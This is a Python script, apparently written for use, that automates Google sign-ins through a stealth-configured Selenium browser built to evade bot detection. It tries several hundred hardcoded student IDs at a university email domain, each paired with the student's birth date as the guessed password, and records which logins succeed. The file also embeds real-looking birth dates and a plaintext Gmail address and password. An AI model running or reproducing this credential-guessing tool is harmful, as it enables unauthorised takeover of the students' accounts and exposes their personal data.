import asyncio
import aiohttp
import time
import random
from concurrent.futures import ThreadPoolExecutor
from selenium import webdriver
from selenium.webdriver.common.by import By
from selenium.webdriver.support.ui import WebDriverWait
from selenium.webdriver.support import expected_conditions as EC
from selenium.webdriver.chrome.options import Options
from selenium.common.exceptions import TimeoutException, WebDriverException
import json
import logging

class GoogleLoginChecker:
    def __init__(self, max_workers=5, headless=True):
        self.max_workers = max_workers
        self.headless = headless
        self.results = []
        
        # Setup logging
        logging.basicConfig(level=logging.INFO, format='%(asctime)s - %(message)s')
        self.logger = logging.getLogger(__name__)
        
    def get_driver(self):
        """Create stealth Chrome driver with anti-detection"""
        options = Options()
        if self.headless:
            options.add_argument("--headless=new")
        
        # Anti-detection measures
        options.add_argument("--no-sandbox")
        options.add_argument("--disable-dev-shm-usage")
        options.add_argument("--disable-blink-features=AutomationControlled")
        options.add_experimental_option("excludeSwitches", ["enable-automation"])
        options.add_experimental_option('useAutomationExtension', False)
        
        # Real browser simulation
        options.add_argument("--user-agent=Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36")
        options.add_argument("--accept-lang=en-US,en;q=0.9")
        options.add_argument("--accept-encoding=gzip, deflate, br")
        options.add_argument("--accept=text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8")
        
        # Disable automation indicators
        options.add_argument("--disable-extensions")
        options.add_argument("--disable-plugins")
        options.add_argument("--disable-images")
        options.add_argument("--no-first-run")
        options.add_argument("--disable-default-apps")
        
        driver = webdriver.Chrome(options=options)
        
        # Execute stealth scripts
        driver.execute_script("Object.defineProperty(navigator, 'webdriver', {get: () => undefined})")
        driver.execute_cdp_cmd('Network.setUserAgentOverride', {
            "userAgent": "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36"
        })
        driver.execute_cdp_cmd("Page.addScriptToEvaluateOnNewDocument", {
            "source": """
                Object.defineProperty(navigator, 'webdriver', {
                  get: () => undefined,
                });
                window.chrome = {
                  runtime: {},
                };
                Object.defineProperty(navigator, 'languages', {
                  get: () => ['en-US', 'en'],
                });
                Object.defineProperty(navigator, 'plugins', {
                  get: () => [1, 2, 3, 4, 5],
                });
            """
        })
        
        return driver
    
    def check_single_account(self, email, password):
        """Check single Google account login with human-like behavior"""
        driver = None
        try:
            driver = self.get_driver()
            driver.set_page_load_timeout(45)
            driver.implicitly_wait(10)
            
            # Random delay before start
            time.sleep(random.uniform(2, 5))
            
            # Navigate to Google login
            driver.get("https://accounts.google.com/signin/v2/identifier?continue=https%3A%2F%2Fmyaccount.google.com%2F")
            
            # Human-like wait
            time.sleep(random.uniform(3, 6))
            
            # Find and fill email with human-like typing
            email_input = WebDriverWait(driver, 20).until(
                EC.element_to_be_clickable((By.ID, "identifierId"))
            )
            
            # Clear and type email slowly
            email_input.clear()
            time.sleep(random.uniform(0.5, 1.5))
            
            for char in email:
                email_input.send_keys(char)
                time.sleep(random.uniform(0.05, 0.15))
            
            time.sleep(random.uniform(1, 3))
            
            # Click next button
            next_btn = WebDriverWait(driver, 15).until(
                EC.element_to_be_clickable((By.ID, "identifierNext"))
            )
            driver.execute_script("arguments[0].click();", next_btn)
            
            # Wait for password field with better detection
            time.sleep(random.uniform(3, 6))
            
            # Try multiple selectors for password field
            password_selectors = [
                (By.NAME, "password"),
                (By.CSS_SELECTOR, "input[type='password']"),
                (By.CSS_SELECTOR, "#password input"),
                (By.XPATH, "//input[@type='password']")
            ]
            
            password_input = None
            for selector in password_selectors:
                try:
                    password_input = WebDriverWait(driver, 15).until(
                        EC.element_to_be_clickable(selector)
                    )
                    break
                except:
                    continue
            
            if not password_input:
                return {"email": email, "status": "FAILED", "message": "Password field not found"}
            
            # Type password slowly
            password_input.clear()
            time.sleep(random.uniform(0.5, 1.5))
            
            for char in password:
                password_input.send_keys(char)
                time.sleep(random.uniform(0.05, 0.15))
            
            time.sleep(random.uniform(1, 3))
            
            # Click password next
            pass_next_selectors = [
                (By.ID, "passwordNext"),
                (By.CSS_SELECTOR, "#passwordNext"),
                (By.XPATH, "//div[@id='passwordNext']")
            ]
            
            for selector in pass_next_selectors:
                try:
                    pass_next = WebDriverWait(driver, 10).until(
                        EC.element_to_be_clickable(selector)
                    )
                    driver.execute_script("arguments[0].click();", pass_next)
                    break
                except:
                    continue
            
            # Wait longer for response
            time.sleep(random.uniform(5, 10))
            
            # Check multiple success/failure indicators
            max_wait = 30
            start_time = time.time()
            
            while time.time() - start_time < max_wait:
                current_url = driver.current_url
                page_source = driver.page_source.lower()
                
                # Success indicators
                if any(indicator in current_url for indicator in [
                    "myaccount.google.com", 
                    "accounts.google.com/ManageAccount",
                    "google.com/account"
                ]):
                    return {"email": email, "status": "SUCCESS", "message": "Login successful"}
                
                # Failure indicators
                if any(indicator in current_url for indicator in [
                    "signin/rejected",
                    "signin/challenge",
                    "recovery"
                ]):
                    return {"email": email, "status": "FAILED", "message": "Account suspended/locked"}
                
                # Check for error messages in page
                error_indicators = [
                    "wrong password", "incorrect password", "couldn't sign you in",
                    "account disabled", "suspended", "verify your identity"
                ]
                
                if any(error in page_source for error in error_indicators):
                    return {"email": email, "status": "FAILED", "message": "Invalid credentials or account issue"}
                
                # Check for 2FA/verification
                if any(indicator in page_source for indicator in [
                    "verify it's you", "2-step verification", "phone number",
                    "verification code", "security code"
                ]):
                    return {"email": email, "status": "REQUIRES_2FA", "message": "2FA/verification required"}
                
                time.sleep(2)
            
            # If we reach here, it's likely a timeout or unknown state
            final_url = driver.current_url
            if "accounts.google.com/signin" in final_url:
                return {"email": email, "status": "FAILED", "message": "Login failed - still on signin page"}
            else:
                return {"email": email, "status": "UNKNOWN", "message": f"Unknown state - URL: {final_url}"}
                    
        except TimeoutException:
            return {"email": email, "status": "TIMEOUT", "message": "Request timeout - possible bot detection"}
        except WebDriverException as e:
            return {"email": email, "status": "ERROR", "message": f"WebDriver error: {str(e)[:100]}"}
        except Exception as e:
            return {"email": email, "status": "ERROR", "message": f"Unexpected error: {str(e)[:100]}"}
        finally:
            if driver:
                try:
                    driver.quit()
                except:
                    pass
    
    def process_accounts(self, accounts):
        """Process accounts with ThreadPoolExecutor for high performance"""
        start_time = time.time()
        
        with ThreadPoolExecutor(max_workers=self.max_workers) as executor:
            futures = []
            
            for user_id, birth_date in accounts:
                email = f"{user_id}@student.gunadarma.ac.id"
                password = birth_date.replace("-", "")
                
                future = executor.submit(self.check_single_account, email, password)
                futures.append(future)
                
                self.logger.info(f"Queued: {email}")
            
            # Collect results as they complete
            for i, future in enumerate(futures):
                try:
                    result = future.result(timeout=60)
                    self.results.append(result)
                    
                    status_color = "✓" if result["status"] == "SUCCESS" else "✗"
                    self.logger.info(f"{status_color} [{i+1}/{len(futures)}] {result['email']}: {result['status']}")
                    
                except Exception as e:
                    error_result = {
                        "email": f"account_{i}",
                        "status": "ERROR", 
                        "message": f"Future error: {str(e)}"
                    }
                    self.results.append(error_result)
        
        end_time = time.time()
        self.logger.info(f"Total processing time: {end_time - start_time:.2f} seconds")
        
        return self.results
    
    def save_results(self, filename="login_results.json"):
        """Save results to JSON file"""
        with open(filename, 'w') as f:
            json.dump(self.results, f, indent=2)
        
        # Print summary
        success_count = sum(1 for r in self.results if r["status"] == "SUCCESS")
        total_count = len(self.results)
        
        print(f"\n{'='*60}")
        print(f"SUMMARY REPORT")
        print(f"{'='*60}")
        print(f"Total accounts checked: {total_count}")
        print(f"Successful logins: {success_count}")
        print(f"Failed logins: {total_count - success_count}")
        print(f"Success rate: {(success_count/total_count)*100:.1f}%")
        print(f"Results saved to: {filename}")
        print(f"{'='*60}")

# Account data
ACCOUNTS = [
  ('15210003', '2002-05-23'),
('15210005', '2003-04-22'),
('15210007', '2000-12-06'),
('15210008', '2002-06-30'),
('15210009', '2003-07-02'),
('15210010', '2000-09-20'),
('15210011', '2002-01-15'),
('15210012', '2002-07-13'),
('15210013', '2001-03-31'),
('15210016', '2003-04-30'),
('15210022', '2002-05-21'),
('15210023', '2002-09-22'),
('15210024', '2001-09-16'),
('15210026', '2002-03-08'),
('15210032', '2002-03-27'),
('15210033', '2002-01-07'),
('15210034', '2001-07-01'),
('15210037', '2002-07-07'),
('15210038', '2001-03-17'),
('15210042', '2003-12-18'),
('15210043', '2002-02-24'),
('15210044', '2001-10-25'),
('15210045', '2000-10-07'),
('15210046', '2001-05-12'),
('15210047', '2001-02-07'),
('15210051', '2001-12-05'),
('15210052', '2001-08-03'),
('15210053', '2002-12-23'),
('15210055', '2003-07-27'),
('15210056', '2003-04-04'),
('15210057', '2003-12-17'),
('15210059', '2000-09-30'),
('15210060', '2002-07-05'),
('15210061', '2003-12-02'),
('15210062', '2001-12-09'),
('15210065', '2002-12-04'),
('15210067', '2003-06-12'),
('15210068', '2001-11-08'),
('15210069', '2001-04-14'),
('15210071', '2001-10-05'),
('15210072', '2000-12-02'),
('15210076', '2002-09-20'),
('15210078', '2001-09-01'),
('15210079', '2002-12-08'),
('15210080', '2003-01-15'),
('15210081', '2003-02-26'),
('15210083', '2001-12-21'),
('15210084', '2002-10-24'),
('15210087', '2003-09-03'),
('15210089', '2001-08-14'),
('15210090', '2003-05-12'),
('15210092', '2003-05-14'),
('15210095', '2002-05-20'),
('15210096', '2003-05-10'),
('15210099', '2003-01-31'),
('15210100', '2003-07-01'),
('15210101', '2001-09-02'),
('15210103', '2003-05-13'),
('15210104', '2002-08-30'),
('15210105', '2003-11-29'),
('15210106', '2003-04-09'),
('15210107', '2002-10-16'),
('15210108', '2002-08-11'),
('15210110', '2003-05-20'),
('15210111', '2000-05-18'),
('15210113', '2002-04-23'),
('15210115', '2003-05-09'),
('15210116', '2003-10-04'),
('15210118', '2002-11-15'),
('15210119', '2003-06-01'),
('15210121', '2002-03-04'),
('15210125', '2001-04-22'),
('15210127', '2002-12-03'),
('15210129', '2002-01-04'),
('15210130', '2003-07-22'),
('15210132', '2003-06-15'),
('15210133', '2003-05-10'),
('15210134', '2003-04-04'),
('15210135', '2003-01-22'),
('15210138', '2002-08-12'),
('15210140', '2002-07-04'),
('15210144', '2000-12-28'),
('15210145', '2003-05-09'),
('15210146', '2003-07-11'),
('15210147', '2002-11-13'),
('15210148', '2002-12-09'),
('15210149', '2003-02-13'),
('15210150', '2002-11-02'),
('15210151', '2003-02-14'),
('15210152', '2002-08-02'),
('15210153', '2003-02-08'),
('15210154', '2001-10-24'),
('15210155', '2002-12-11'),
('15210156', '2002-10-21'),
('15210157', '2003-07-14'),
('15210158', '2001-12-13'),
('15210159', '2000-04-27'),
('15210161', '2003-06-26'),
('15210163', '2002-04-20'),
('15210164', '2002-11-15'),
('15210165', '2003-02-19'),
('15210166', '2002-12-20'),
('15210167', '2003-06-06'),
('15210169', '2002-07-28'),
('15210171', '2002-05-18'),
('15210172', '2003-11-09'),
('15210173', '2001-10-23'),
('15210175', '2003-09-15'),
('15210177', '2002-06-06'),
('15210179', '2002-06-26'),
('15210180', '2002-07-16'),
('15210182', '2002-04-11'),
('15210183', '2000-02-28'),
('15210185', '2003-02-20'),
('15210186', '2002-03-23'),
('15210187', '2003-04-24'),
('15210188', '2002-11-09'),
('15210189', '2003-05-23'),
('15210190', '2003-05-14'),
('15210191', '2003-11-25'),
('15210193', '2001-04-11'),
('15210194', '2002-09-30'),
('15210195', '2002-05-26'),
('15210196', '2000-04-25'),
('15210197', '2003-03-19'),
('15210198', '2004-01-16'),
('15210200', '2003-10-17'),
('15210201', '2001-10-19'),
('15210202', '2003-03-14'),
('15210203', '2002-05-30'),
('15210204', '2003-02-13'),
('15210205', '2003-06-26'),
('15210206', '2003-02-04'),
('15210207', '2003-04-15'),
('15210208', '2002-02-10'),
('15210210', '2003-05-17'),
('15210214', '2003-08-08'),
('15210215', '2003-11-09'),
('15210216', '2003-06-23'),
('15210217', '2001-06-24'),
('15210218', '2003-09-28'),
('15210219', '2003-02-27'),
('15210220', '2002-11-18'),
('15210221', '2003-07-07'),
('15210224', '2002-07-04'),
('15210227', '2002-12-29'),
('15210228', '2003-05-27'),
('15210231', '2003-07-11'),
('15210232', '2002-08-13'),
('15210233', '2002-08-15'),
('15210234', '2002-08-15'),
('15210235', '2003-03-26'),
('15210236', '2003-08-09'),
('15210237', '2002-09-18'),
('15210238', '2001-07-06'),
('15210239', '2002-03-18'),
('15210240', '2002-12-10'),
('15210241', '2004-04-01'),
('15210242', '2002-01-07'),
('15210243', '2003-10-22'),
('15210246', '2003-04-28'),
('15210248', '2002-11-27'),
('15210249', '2003-05-30'),
('15210252', '2003-03-06'),
('15210253', '2002-12-31'),
('15210254', '2003-07-20'),
('15210257', '2000-10-04'),
('15210259', '2003-01-01'),
('15210261', '2003-03-11'),
('15210262', '2003-03-19'),
('15210264', '2002-09-11'),
('15210265', '2003-07-06'),
('15210266', '2002-10-20'),
('15210267', '2003-07-15'),
('15210269', '2002-11-17'),
('15210271', '2002-10-18'),
('15210272', '2001-01-10'),
('15210273', '2002-12-24'),
('15210274', '2001-12-23'),
('15210275', '2003-07-27'),
('15210276', '2003-03-26'),
('15210277', '2002-11-28'),
('15210278', '2002-10-18'),
('15210279', '2003-09-22'),
('15210280', '2003-05-25'),
('15210281', '2001-08-19'),
('15210282', '2003-09-27'),
('15210283', '2003-08-13'),
('15210284', '2002-10-08'),
('15210285', '2000-02-28'),
('15210287', '2003-03-06'),
('15210289', '2003-02-22'),
('15210290', '2003-09-29'),
('15210291', '2003-01-28'),
('15210292', '2002-11-19'),
('15210293', '2001-12-25'),
('15210294', '2003-02-14'),
('15210295', '2003-02-10'),
('15210296', '2002-08-04'),
('15210297', '2001-08-16'),
('15210298', '2003-02-24'),
('15210300', '2003-07-09'),
('15210301', '2003-04-27'),
('15210302', '2003-03-30'),
('15210303', '2003-04-03'),
('15210304', '2002-11-09'),
('15210305', '2003-05-19'),
('15210307', '2002-12-28'),
('15210308', '2001-02-10'),
('15210309', '2001-02-09'),
('15210311', '2003-03-20'),
('15210312', '2002-07-02'),
('15210317', '2002-12-28'),
('15210318', '2002-12-10'),
('15210320', '2001-12-09'),
('15210321', '2003-02-03'),
('15210322', '2002-09-26'),
('15210324', '2003-11-07'),
('15210325', '2003-06-28'),
('15210327', '2001-05-09'),
('15210328', '2000-01-17'),
('15210329', '2002-06-11'),
('15210330', '2003-05-13'),
('15210331', '2002-04-24'),
('15210334', '2003-10-22'),
('15210335', '2003-03-01'),
('15210336', '2002-09-14'),
('15210337', '2003-01-01'),
('15210338', '2002-08-31'),
('15210339', '2003-05-11'),
('15210340', '2003-05-03'),
('15210341', '2003-06-19'),
('15210342', '2001-05-06'),
('15210343', '2003-05-12'),
('15210345', '2000-04-13'),
('15210348', '2000-10-19'),
('15210349', '2003-05-16'),
('15210350', '2003-05-26'),
('15210351', '2002-09-24'),
('15210352', '2000-09-29'),
('15210353', '2002-03-23'),
('15210354', '2002-07-06'),
('15210355', '2003-02-23'),
('15210356', '2003-06-13'),
('15210357', '2003-04-22'),
('15210361', '2003-02-28'),
('15210364', '2002-12-24'),
('15210365', '2002-01-22'),
('15210368', '2002-11-06'),
('15210369', '2003-04-23'),
('15210370', '2002-10-27'),
('15210371', '2003-03-24'),
('15210372', '2003-08-03'),
('15210373', '2002-10-05'),
('15210374', '2003-04-14'),
('15210375', '2003-05-04'),
('15210376', '2001-11-05'),
('15210377', '2003-05-23'),
('15210378', '2000-08-31'),
('15210379', '2003-05-14'),
('15210380', '2003-06-24'),
('15210381', '2002-09-10'),
('15210382', '2003-04-17'),
('15210383', '2002-10-01'),
('15210384', '2003-04-22'),
('15210386', '2003-10-08'),
('15210387', '2003-06-14'),
('15210388', '2003-09-05'),
('15210389', '2003-08-27'),
('15210390', '2003-02-02'),
('15210391', '2003-07-21'),
('15210392', '2003-04-09'),
('15210395', '2003-03-02'),
('15210397', '2002-10-25'),
('15210398', '2002-03-23'),
('15210399', '2003-03-22'),
('15210400', '2000-11-03'),
('15210401', '2002-11-26'),
('15210402', '2003-04-12'),
('15210403', '2002-07-26'),
('15210404', '2002-06-05'),
('15210405', '2001-12-25'),
('15210406', '2002-12-27'),
('15210408', '2002-09-11'),
('15210409', '2002-10-26'),
('15210410', '2002-07-21'),
('15210412', '2003-08-15'),
('15210414', '2003-04-04'),
('15210417', '2003-03-15'),
('15210418', '2003-08-21'),
('15210420', '2001-12-20'),
('15210421', '2003-05-10'),
('15210424', '2002-07-17'),
('15210426', '2002-11-08'),
('15210427', '2001-12-30'),
('15210428', '2000-09-16'),
('15210430', '2001-05-24'),
('15210431', '2003-01-08'),
('15210432', '2003-04-13'),
('15210433', '2003-07-25'),
('15210438', '2002-10-09'),
('15210440', '2003-02-19'),
('15210441', '2003-05-01'),
('15210442', '2000-12-28'),
('15210443', '2002-12-02'),
('15210444', '2003-07-25'),
('15210445', '2002-07-05'),
('15210446', '2002-11-08'),
('15210449', '2002-09-16'),
('15210450', '2000-05-12'),
('15210453', '2000-01-23'),
('15210455', '2003-03-14'),
('15210458', '2001-01-02'),
('15210460', '2002-01-27'),
('15210463', '2003-06-11'),
('15210464', '2002-04-29'),
('15210465', '2003-05-23'),
('15210468', '2002-04-27'),
('15210469', '2002-02-11'),
('15210471', '2000-09-05'),
('15210473', '2001-12-12'),
('15210475', '2002-10-20'),
('15210476', '2003-06-13'),
('15210477', '2001-02-14'),
('15210478', '2001-02-27'),
('15210480', '2003-08-03'),
('15210481', '2001-07-27'),
('15210484', '2001-02-15'),
('15210488', '2003-05-09'),
('15210489', '2003-04-15'),
('15210490', '2001-11-29'),
('15210494', '2000-08-22'),
('15210496', '2003-07-13'),
('15210497', '2003-08-04'),
('15210500', '2001-03-31'),
('15210502', '2002-05-06'),
('15210504', '2001-10-15'),
]

def main():
    # Test with single account first
    test_account = ("test_user", "test_pass")  # Replace with your actual credentials
    
    # Initialize checker with conservative settings
    checker = GoogleLoginChecker(
        max_workers=1,      # Start with 1 to avoid rate limiting
        headless=False      # Set True once working
    )
    
    print("Testing Google Login Checker...")
    print("IMPORTANT: Replace test credentials in main() function")
    
    # Test single account
    email = "akhmadaldo4@gmail.com"  # Replace with actual email
    password = "Sontoloyo123"       # Replace with actual password
    
    print(f"Testing login for: {email}")
    
    result = checker.check_single_account(email, password)
    print(f"Result: {result}")
    
    # Uncomment below for bulk processing after testing
    """
    print(f"Processing {len(ACCOUNTS)} accounts...")
    results = checker.process_accounts(ACCOUNTS)
    checker.save_results("google_login_results.json")
    """

if __name__ == "__main__":
    main()